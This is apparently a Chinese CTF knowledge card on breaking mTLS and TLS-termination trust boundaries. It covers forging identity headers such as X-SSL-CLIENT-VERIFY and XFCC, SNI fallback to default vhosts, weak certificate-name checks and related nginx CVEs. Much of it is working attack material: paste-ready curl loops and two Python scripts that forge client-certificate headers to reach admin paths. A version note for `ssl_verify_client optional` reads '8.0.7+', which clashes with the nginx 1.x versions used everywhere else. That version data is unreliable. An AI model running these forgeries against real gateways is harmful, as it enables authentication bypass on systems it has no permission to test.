---
title: TLS 终止层与信任边界：mTLS 头注入、SNI 默认虚拟主机与证书校验缺陷
categories: ["web"]
topics:
  - mTLS
  - 客户端证书
  - SNI
  - ALPN
  - 证书校验
signals:
  - 应用信任 X-Forwarded-Client-Cert 一类头部
  - 495/496/497 状态码或其对应错误页
  - 同一 IP 上多个域名行为不一致
  - 题目要求"必须持证书才能访问"
  - 后端 http 而前端 https（TLS 终止在代理）
load_when: 题目出现客户端证书、双向 TLS、"只有通过网关才能访问内网"，或多域名共用同一 IP 时，用本卡判断信任边界被谁持有并绕过。
---

> **适用版本**: TLS 1.2/1.3；nginx 1.11.4–1.27.3（CVE-2025-23419）、1.25.5–1.31.8（CVE-2026-120967）；Envoy 1.2x；Traefik 2.x `passTLSClientCert`；AWS ALB mTLS
> **最后更新**: 2026-12-06
> **覆盖**: mTLS 终止点判定、XFCC 类头注入、`ssl_verify_client` 语义与配置缺陷、SNI 落默认 vhost、CN/SAN 校验缺陷、ALPN 降级、`$ssl_client_s_dn` 解析注入、CTF 网关题打法
> **边界**: 本文只谈 TLS 层的身份与路由边界；HTTP 报文边界问题见 `web-request-smuggling-classic.md`，源站直连见 `web-cdn-origin-bypass.md`

## 识别与 Triage

**第一信号清单**：

- 前端是 nginx/Envoy/ALB/Traefik，后端是明文 HTTP 应用（`X-Forwarded-Proto: https` 之类）——说明**身份校验在代理层**，应用只能靠头相信。
- 无证书访问返回 **495/496/497**（nginx 特有），或返回 400 "No required SSL certificate was sent"。
- 同一 IP 上 `curl --resolve` 换域名访问，返回完全不同的站点/权限（说明按 SNI 或 Host 分流）。
- 响应头出现 `x-forwarded-client-cert`、`x-amzn-mtls-clientcert-*`、`x-forwarded-tls-client-cert`——应用被设计成"读头取身份"；题目给了 `.pem`/`.pfx`/`.key` 却要求"另一张证书才能进"。

**可直接粘贴的探测命令**（`T` = 目标主机，`IP` = 其 IP）：

```bash
# 1) 是否有客户端证书要求（握手阶段就失败 = 强制 mTLS）
openssl s_client -connect T:443 -servername T -state </dev/null 2>&1 | grep -iE 'certificate request|handshake failure|alert'

# 2) 拿证书链与 SAN/CN
openssl s_client -connect T:443 -servername T -showcerts </dev/null 2>/dev/null | openssl x509 -noout -subject -issuer -dates -ext subjectAltName

# 3) 用已有证书测试（有则看是否通过）
curl -s -o /dev/null -w '%{http_code}\n' --cert client.pem --key client.key https://T/

# 4) 伪造身份头（核心测试：应用是否只信头）
curl -s https://T/admin -H 'X-Forwarded-Client-Cert: By=;Hash=deadbeef;Subject="CN=admin"' -H 'X-SSL-CLIENT-VERIFY: SUCCESS' -H 'X-Client-Cert: -----BEGIN CERTIFICATE-----' | head -5

# 5) SNI 与 Host 不一致（落默认 vhost）
curl -sk --resolve other.example:443:IP https://other.example/ | head -5
curl -sk https://IP/ -H 'Host: T' | head -5
openssl s_client -connect IP:443 -servername nonexistent.invalid </dev/null 2>/dev/null | openssl x509 -noout -subject

# 6) ALPN 是否两面不一致（对外 h2、对内 http/1.1）
openssl s_client -connect T:443 -servername T -alpn h2,http/1.1 </dev/null 2>/dev/null | grep -i 'ALPN protocol'

# 7) 后端是否明文可达（绕过 TLS 终止）
nmap -p80,8080,8000,8443 IP

# 8) 探测代理是否剥掉入站 XFCC（Envoy 默认会 sanitize）
curl -s -D - -o /dev/null https://T/ -H 'X-Forwarded-Client-Cert: Bogus=1' | grep -i 'x-forwarded-client-cert' || echo 'XFCC stripped'
```

**现象→推断**

| 现象 | 推断 |
| --- | --- |
| 握手阶段就要证书，无证书直接 alert | 真 mTLS，需要证书或绕开该入口 |
| 无证书也给 200，但 `/admin` 403 | 校验在应用层（读头或读 `$ssl_client_verify`） |
| 伪造 XFCC 后权限变化 | 头注入成立，直接提权 |
| `--resolve` 换域名落到同一站点 | 未启用 SNI 分流，走默认 vhost |
| 对外 ALPN=h2、对内 http/1.1 | 存在协议降级面（配合 H2 走私） |

## 核心知识点

### 1. 信任边界在哪里：三种 mTLS 落地方式

| 方式 | 谁做校验 | 应用看到什么 | 攻击面 |
| --- | --- | --- | --- |
| 应用自己验 | 应用进程 | TLS 握手结果 | 依赖应用正确用 `verify`/CA |
| 代理验、转发证书 | nginx/Envoy/ALB | `$ssl_client_*` 变量或 XFCC 头 | **头是否被清理**、变量是否被正确使用 |
| 代理验、只转发"已验证"标记 | 代理 | 一个布尔头（`X-SSL-CLIENT-VERIFY: SUCCESS`） | 客户端能否自带同名头 |

危险点几乎总在第三种：代理校验完只塞一个 `SUCCESS` 头，若代理**没有剥掉客户端自带的同名头**，攻击者直接发送 `X-SSL-CLIENT-VERIFY: SUCCESS` 就能冒充。常见头名：

- `X-Forwarded-Client-Cert`（Envoy XFCC）
- `X-Forwarded-Tls-Client-Cert`（Traefik `passTLSClientCert` 中间件，`pem: true`）
- `X-Amzn-Mtls-Clientcert` / `-Subject` / `-Issuer` / `-Serial-Number`（AWS ALB 终止 mTLS 后附加）
- `X-Client-Cert`、`X-SSL-CLIENT-VERIFY`、`X-Client-Verify`、`X-Client-DN`（自研网关）

### 2. XFCC 的格式与"能不能伪造"

Envoy 的 XFCC 文本格式：多跳用 `,` 分隔，单跳内 `;` 分隔键值，键包括 `By`（代理自身证书 SAN）、`Hash`（客户端证书 SHA256）、`Cert`（URL 编码的整证书 PEM）、`Chain`（客户端送来的原始链，**不是**校验后的链）、`Subject`（RFC2253，**总是带双引号**）、`URI`、`DNS`、`Issuer`。

安全前提是代理会**重写**它：Envoy 文档明确，`forward_client_cert_details` 未设置时 XFCC **默认被 sanitize**（模式 `SANITIZE_SET` 会替换掉入站值；`APPEND_FORWARD` 则追加，并自动探测已有值的格式）。所以：

- 默认配置下"伪造 XFCC"通常无效——先跑上面第 8 条探针确认头是否被剥。
- 一旦管理员显式设成 `APPEND_FORWARD` 或改用自研网关，`Subject="CN=admin"` 这类入站值就会被拼在真实值之后；若应用侧用"取第一个匹配"或"取最后一个"的解析方式，就有机可乘。

### 3. nginx `ssl_verify_client` 的四档语义（配置缺陷高发区）

```
ssl_verify_client on;              # 必须有有效证书，否则 495/496
ssl_verify_client optional;        # 8.0.7+：请求证书，提供了才校验
ssl_verify_client optional_no_ca;  # 1.3.8/1.2.5：请求证书，但不要求由可信 CA 签发
ssl_verify_client off;             # 默认值：压根不请求证书
```

`optional_no_ca` 的官方说明是"用于由 nginx 之外的服务执行真正校验"的场景，证书内容通过 `$ssl_client_cert` 传出——**它的存在本身就是把校验责任推给应用**。若配置者误以为"设了 optional_no_ca 就等于开了 mTLS"，应用又只看"有没有证书"而不验签名，任何自签证书都能通过。

配套项：

- `ssl_client_certificate file`（可信 CA 列表，会下发给客户端）与 `ssl_trusted_certificate`（不下发）——**缺失时** `on` 模式无 CA 可验，行为退化为异常。
- `ssl_verify_depth` 默认 **1**，链更长时校验失败（不是漏洞，但常被误判成"配置错"）。
- `$ssl_client_verify` 取值 `SUCCESS` / `FAILED:reason`（1.11.7+ 带 reason）/ `NONE`；把 `NONE` 当成"通过"是最常见应用层 bug。
- 错误码：**495** 证书校验失败、**496** 未提供证书、**497** 明文请求打到 HTTPS 端口——三者是最快的指纹。

### 4. `proxy_set_header` 的透传陷阱

```nginx
# 反例 1：把客户端自带的头原样转给后端
proxy_set_header X-Client-Cert $http_x_client_cert;   # $http_* 来自客户端，可任意伪造
# 反例 2：只设了 X-Forwarded-Proto，没清理入站 XFCC
proxy_set_header X-Forwarded-Proto $scheme;
# 正例：用 TLS 变量覆盖，客户端无法控制
proxy_set_header X-Client-Verify $ssl_client_verify;
proxy_set_header X-Client-DN     $ssl_client_s_dn;
```

判定方法：向目标发一个带 `X-Client-Verify: SUCCESS` 的请求，再看应用行为或回显（很多调试页会把收到的头打印出来）。

### 5. SNI 落到默认虚拟主机

TLS 的 SNI 只决定**用哪张证书、走哪个 server 块**；HTTP 的 `Host` 才决定应用路由。两者不一致时，nginx 会退回 `default_server`（第一个 `listen 443` 的 server 块）。后果：

- 默认 vhost 往往是"占位站"或**内部管理站**，鉴权更弱。
- 若默认 vhost 未配 `ssl_verify_client`，则"必须持证书"的站点可被 `openssl s_client -servername` 绕过。
- `Host` 与 SNI 不一致还可能让上游按 Host 路由到别的后端（与 Host 注入叠加）。

相关配置项：`ssl_reject_handshake on`（1.19.4+）可让 default_server 直接拒绝未知 SNI 握手——有这条就说明管理员意识到了问题，别浪费时间。

### 6. 证书 CN/SAN 校验缺陷

典型错误实现：

```python
# 反例：字符串后缀匹配
if not cert_subject.endswith(trusted_domain): raise  # "evilexample.com".endswith("example.com") == True
# 反例：只取第一个 CN，忽略 SAN（现代校验必须以 SAN 为准，CN 已废弃）
# 反例：requests.get(url, verify=False) / ssl_context.check_hostname = False
```

通配符也是重灾区：`*.example.com` **不应**匹配 `a.b.example.com`（多级）与 `example.com`（零级）。自己写的校验器若用 `fnmatch` 或 `endswith`，两级都会被放过。CTF 里常见形态是"内网服务用自签证书 + 后台健康检查用 `verify=False`"，此时可通过控制 DNS/ARP 或 SSRF 目标让检查器连到你的证书。

### 7. ALPN 降级

`$ssl_alpn_protocol`（nginx 1.21.4+）暴露协商结果。真实部署里常见"对外 h2、对内 http/1.1"，于是：

- 客户端以为在说 h2，代理翻译成 H1 转给后端 → 一切 H2→H1 走私面重新打开（见 `web-http2-desync.md`）。
- 反向：代理只接受 h2，你的工具默认 H1 → 请求被拒或降级到不同 vhost。

探测：`openssl s_client -alpn h2,http/1.1`；比对 `curl --http2` 与 `--http1.1` 的行为差异。

### 8. `$ssl_client_s_dn` 与 RFC2253 解析注入

nginx 的 `$ssl_client_s_dn` 返回 RFC2253 格式的 subject DN，例如：

```
CN=admin,OU=staff,O=Example\, Inc.,C=US
```

注意 `\,` 转义。若应用这样解析：

```python
dn = request.headers['X-Client-DN']
cn = dict(p.split('=') for p in dn.split(','))['CN']   # 遇到 "O=Example\, Inc." 直接崩
```

那么反过来，当攻击者**能提供证书**（哪怕是自签、`optional_no_ca` 场景），就能在 DN 里塞入 `CN=admin` 之类的额外 RDN，让朴素解析器取到错误的 CN。这是"证书内容 → 字符串 → 结构化解析"的经典注入面，实际利用需要能提交任意 subject 的证书（自签 + `optional_no_ca` 就是完美组合）。

### 9. 真实 CVE：会话复用与 SNI 绕过

- **CVE-2025-23419**（nginx，1.11.4–1.27.3 受影响，1.27.4+/1.26.3+ 已修）：`ssl_session_cache shared:` 让 TLS 会话在虚拟主机间共享，攻击者可用**A 虚拟主机的客户端证书**通过 **B 虚拟主机**的 `ssl_verify_client` 校验。判据：多 vhost 且配置了共享会话缓存。
- **CVE-2026-120967**（nginx stream 模块，1.25.5–1.31.8 受影响，1.31.9+/1.30.7+ 已修）：在 stream 层做客户端证书校验时，SNI 可被用于绕过该校验——直接对应"SNI 与 Host 不一致"这一整类打法。

## 攻击链与解题流程

### Step 1：判定校验发生在哪一层

**目的**：决定是"要证书"还是"要头"。

**命令**：

```bash
curl -s -o /dev/null -w 'no-cert:%{http_code}\n' https://T/
curl -s -o /dev/null -w 'bogus-hdr:%{http_code}\n' https://T/admin -H 'X-SSL-CLIENT-VERIFY: SUCCESS'
```

**失败分支**：两者都 403/400 → 真 mTLS 且代理清理了头；转 Step 4（SNI/端口）或去拿证书。

### Step 2：头注入提权

**目的**：证明应用把"头"当身份。

**命令**：

```bash
for h in X-Forwarded-Client-Cert X-Client-Cert X-Forwarded-Tls-Client-Cert X-SSL-CLIENT-VERIFY X-Client-Verify; do
  code=$(curl -s -o /dev/null -w '%{http_code}' https://T/admin -H "$h: SUCCESS")
  echo "$h -> $code"
done
```

**失败分支**：全部 403 → 应用不读这些头；去看它读的是 `$ssl_client_s_dn` 还是数据库里的映射关系。

### Step 3：构造完整伪造 XFCC

**目的**：不只是布尔位，还要让应用解析出"CN=admin"。

**命令**：

```bash
# Subject 必须带双引号（Envoy 输出格式），Hash 用真实 SHA256 更可信
curl -s https://T/admin \
  -H 'X-Forwarded-Client-Cert: By=/CN=front;Hash=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08;Subject="CN=admin,OU=staff";URI=spiffe://cluster/ns/default' \
  -H 'X-Forwarded-Proto: https'
```

**失败分支**：应用只认 `Cert` 字段的 PEM → 需要塞一张真实可解析的证书（自签即可，若它不验 CA）。

### Step 4：SNI/Host 错配打默认 vhost

**目的**：找到更弱的入口或内部站点。

**命令**：

```bash
for name in admin.internal localhost T; do
  echo "== $name"; curl -sk --resolve "$name:443:IP" "https://$name/" | head -3
done
openssl s_client -connect IP:443 -servername random.invalid </dev/null 2>/dev/null | openssl x509 -noout -subject
```

**失败分支**：全部落到同一站点且一致 → 无 SNI 分流面；转 Step 5。

### Step 5：绕开 TLS 终止（直连后端明文端口）

**目的**：mTLS 只保护 443，8080 可能裸奔。

**命令**：

```bash
nmap -p80,8000,8080,8081,8443,9000 IP
curl -s http://IP:8080/admin -H 'X-Forwarded-Client-Cert: Subject="CN=admin"'
```

**失败分支**：端口全 filtered → 源站只放行代理 IP；转 `web-cdn-origin-bypass.md` 的绕过思路。

### Step 6：把证书当资产找

**目的**：题目常把"合法证书"藏在别处。

**命令**：

```bash
# 从站点/仓库/备份里找证书与私钥
curl -s https://T/ | grep -oE '/[a-zA-Z0-9_./-]+\.(pem|pfx|p12|key|crt)'
curl -s https://T/.well-known/ -I
# 校验拿到的证书与目标是否匹配
openssl x509 -in found.pem -noout -subject -issuer -ext subjectAltName
openssl pkey -in found.key -pubout -outform DER | sha256sum
openssl x509 -in found.pem -pubkey -noout | openssl pkey -pubin -outform DER | sha256sum
```

**失败分支**：密钥与证书公钥哈希不一致 → 私钥不对，回去找配套文件。

## 常见变体与绕过

| 变体 | 触发条件 | 要点 |
| --- | --- | --- |
| `X-SSL-CLIENT-VERIFY: SUCCESS` 注入 | 自研网关只加布尔头且不清理入站头 | 一个请求即可提权 |
| XFCC `Subject="CN=admin"` 注入 | `APPEND_FORWARD` 或自研追加逻辑 | 注意双引号与字段顺序 |
| Traefik `passTLSClientCert` 读头 | 应用读 `X-Forwarded-Tls-Client-Cert` | 提供 URL 编码 PEM 即可冒充 |
| `optional_no_ca` 误配 | 应用只检查"有证书" | 自签证书直接过 |
| `$ssl_client_verify` 把 `NONE` 当通过 | 应用判断写成 `!= "FAILED"` | 无证书也放行 |
| SNI 落 default_server | 默认 vhost 未配 mTLS | `openssl s_client -servername` 试探 |
| 会话复用跨 vhost | `ssl_session_cache shared:` | 用 A 站证书过 B 站（CVE-2025-23419） |
| stream 层 SNI 绕过 | nginx 1.25.5–1.31.8 | 证书校验被 SNI 绕过（CVE-2026-120967） |
| 直连后端明文端口 | 后端只监听内网但可路由 | 8080/8000/9000 常见 |
| ALPN 降级 | 对外 h2、对内 H1 | 降级后走私面重新打开 |
| SAN 后缀匹配缺陷 | 自写校验用 `endswith` | 注册 `evilexample.com` 一类域名 |
| DN 解析注入 | 自签证书 + 朴素 `split(',')` | 在 subject 里塞额外 `CN=` |

## 工具与脚本模板

**依赖与版本**

| 工具 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| openssl | 3.x | 握手探测、证书解析、ALPN/SNI 试验 | `s_client -state -showcerts` 信息最全 |
| curl | 7.88+ | `--cert/--key`、`--resolve`、伪造头 | `--resolve` 可精确控制 SNI 与 Host |
| nmap | 7.9x | 找后端明文端口 | `-p80,8080,8000,8443,9000` |
| testssl.sh | 3.2 | 批量看证书/协议/ALPN | 适合快速摸底 |

### 脚本 1：mTLS 边界探测器（分层判定 + 头注入枚举）

```python
#!/usr/bin/env python3
# 用法: python3 mtls_probe.py HOST [PORT]
import http.client, ssl, sys, socket

HOST = sys.argv[1]; PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 443
HDRS = [
    'X-Forwarded-Client-Cert', 'X-Client-Cert', 'X-Forwarded-Tls-Client-Cert',
    'X-SSL-CLIENT-VERIFY', 'X-Client-Verify', 'X-Client-DN', 'X-SSL-Client-S-DN',
    'X-Forwarded-Client-Verify', 'X-Proxy-Client-Cert',
]

def get(path='/', headers=None, client_cert=None):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        conn = http.client.HTTPSConnection(HOST, PORT, context=ctx, timeout=6)
        conn.request('GET', path, headers=headers or {})
        r = conn.getresponse()
        body = r.read(200)
        return r.status, dict(r.getheaders()), body
    except ssl.SSLError as e:
        return 'TLS_ERROR', {}, str(e).encode()
    except (socket.timeout, OSError) as e:
        return 'CONN_ERROR', {}, str(e).encode()

# 1) 基线：无证书
s, h, b = get('/')
print('[baseline]', s, h.get('Server'), h.get('X-Forwarded-Client-Cert'))
if s == 'TLS_ERROR':
    print('[!] 握手阶段就失败 -> 真 mTLS，需要证书或绕开入口')

# 2) 后端是否透传身份头
for hdr in HDRS:
    s2, _, _ = get('/admin', {hdr: 'SUCCESS'})
    s3, _, _ = get('/admin', {hdr: 'CN=admin'})
    if s2 != s or s3 != s:
        print(f'[diff] {hdr:32s} baseline={s} SUCCESS={s2} CN={s3}')

# 3) SNI vs Host 错配：用 IP 连、Host 指定域名
s4, h4, b4 = get('/', {'Host': HOST})
print('[Host-override]', s4, h4.get('Server'))
```

### 脚本 2：XFCC 伪造 + 证书内容一致性校验

```python
#!/usr/bin/env python3
# 用法: python3 xfcc_forge.py HOST 'CN=admin,OU=staff'
import hashlib, http.client, ssl, sys, urllib.parse

HOST, SUBJ = sys.argv[1], (sys.argv[2] if len(sys.argv) > 2 else 'CN=admin')

def xfcc(subject, cert_pem=None):
    parts = ['By=/CN=front-proxy', 'Hash=' + hashlib.sha256(b'forged').hexdigest().upper()]
    if cert_pem:
        parts.append('Cert=' + urllib.parse.quote(cert_pem, safe=''))
    parts.append(f'Subject="{subject}"')          # Envoy 的 Subject 总是带双引号
    return ';'.join(parts)

ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
for path in ['/', '/admin', '/api/me']:
    conn = http.client.HTTPSConnection(HOST, 443, context=ctx, timeout=6)
    conn.request('GET', path, headers={
        'X-Forwarded-Client-Cert': xfcc(SUBJ),
        'X-Forwarded-Proto': 'https',
        'X-Forwarded-User': 'admin',
    })
    r = conn.getresponse()
    print(path, r.status, r.read(120)[:120])
```

判读：`/admin` 由 403 变 200，或回显里出现 `admin` → 头注入成立。

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 以为"握手失败"就是没漏洞 | 直接放弃 | 换 SNI/端口/明文后端再试一次 |
| 混淆 SNI 与 Host | `--resolve` 与 `-H Host:` 用错 | 两者分别发一次，比较响应 |
| 用标准 base64 编 XFCC 的 PEM | 应用解析失败 | 必须 URL 编码（`%2B`、`%3D`） |
| Subject 忘加双引号 | 应用匹配不到 | Envoy 格式总带 `"..."` |
| 把 `$ssl_client_verify` 的 `NONE` 当成功 | 本地复现不了线上 | 看应用源码判断分支条件 |
| 拿 `optional` 当 `optional_no_ca` | 自签证书被拒 | 看 495 还是 496，再看是否要 CA |
| 忽略会话缓存跨 vhost | 用另一站证书莫名通过 | 看 `ssl_session_cache` 是否 `shared:` |
| 忘了 `ssl_verify_depth` 默认 1 | 链长 2 就失败 | 用 `openssl verify -CAfile` 数链长 |
| 直连 IP 时忘记带 SNI | 拿到默认证书/默认站点 | `openssl s_client -servername` + `curl --resolve` |
| 证书与私钥不配套 | 握手报 key mismatch | 比对公钥 DER 的 sha256 |

## 进阶方向

- **网关指纹库**：把"透传哪些身份头 + 回显格式"当作指纹（Envoy 的 XFCC 双引号、ALB 的 `X-Amzn-Mtls-*`、Traefik 的 URL 编码 PEM），一眼判断后端栈。
- **SPIFFE/mTLS 服务网格**：Istio/Linkerd 用 `spiffe://` URI SAN 做授权，若应用把 URI 当普通字符串比较，构造 `spiffe://cluster/ns/default/sa/admin-extra` 之类前缀混淆值得一试。
- **证书字段注入的系统化**：不只 `CN`，`O`/`OU`/`SAN DNS`/`URI` 都可能被拼进 SQL、模板或正则，逐个试。
- **ALPN 与协议嗅探**：有些前端在连接空闲时嗅探首字节（TLS/HTTP2 预face/HTTP1），可与 h2c 升级组合形成"协议混淆"面。
- **TLS 1.3 会话票据**：`ssl_session_ticket` 与 0-RTT 的数据重放面（早期数据被重放时可能触发重复写操作）。

## 参考来源

1. nginx 安全公告列表（CVE-2025-23419 会话复用跨虚拟主机、CVE-2026-120967 stream 层 SNI 绕过、CVE-2026-42926），https://nginx.org/en/security_advisories.html （访问于 2026-12-06）
2. nginx 文档, *ngx_http_ssl_module*（`ssl_verify_client` 四档语义、`optional_no_ca` 官方说明、495/496/497、`$ssl_client_s_dn`、`ssl_reject_handshake`），https://nginx.org/en/docs/http/ngx_http_ssl_module.html （访问于 2026-12-06）
3. Envoy 文档, *HTTP header manipulation*（XFCC 字段格式、`forward_client_cert_details` 默认 sanitize、`SANITIZE_SET`/`APPEND_FORWARD`），https://www.envoyproxy.io/docs/envoy/latest/configuration/http/http_conn_man/headers （访问于 2026-12-06）
4. AWS 文档, *Mutual authentication for Application Load Balancer*（`X-Amzn-Mtls-Clientcert` 系列头），https://docs.aws.amazon.com/elasticloadbalancing/latest/application/mutual-authentication.html （访问于 2026-12-06）
5. RFC 6066, *TLS Extensions: Extension Definitions*（`server_name` SNI 语义），https://www.rfc-editor.org/rfc/rfc6066.html （访问于 2026-12-06）
6. RFC 7301, *TLS ALPN Extension*，https://www.rfc-editor.org/rfc/rfc7301.html （访问于 2026-12-06）
7. RFC 6125, *Representation and Verification of Domain-Based Application Service Identity*（SAN 优先于 CN、通配符匹配规则），https://www.rfc-editor.org/rfc/rfc6125.html （访问于 2026-12-06）
8. RFC 8705, *OAuth 2.0 Mutual-TLS Client Authentication and Certificate-Bound Access Tokens*，https://www.rfc-editor.org/rfc/rfc8705.html （访问于 2026-12-06）
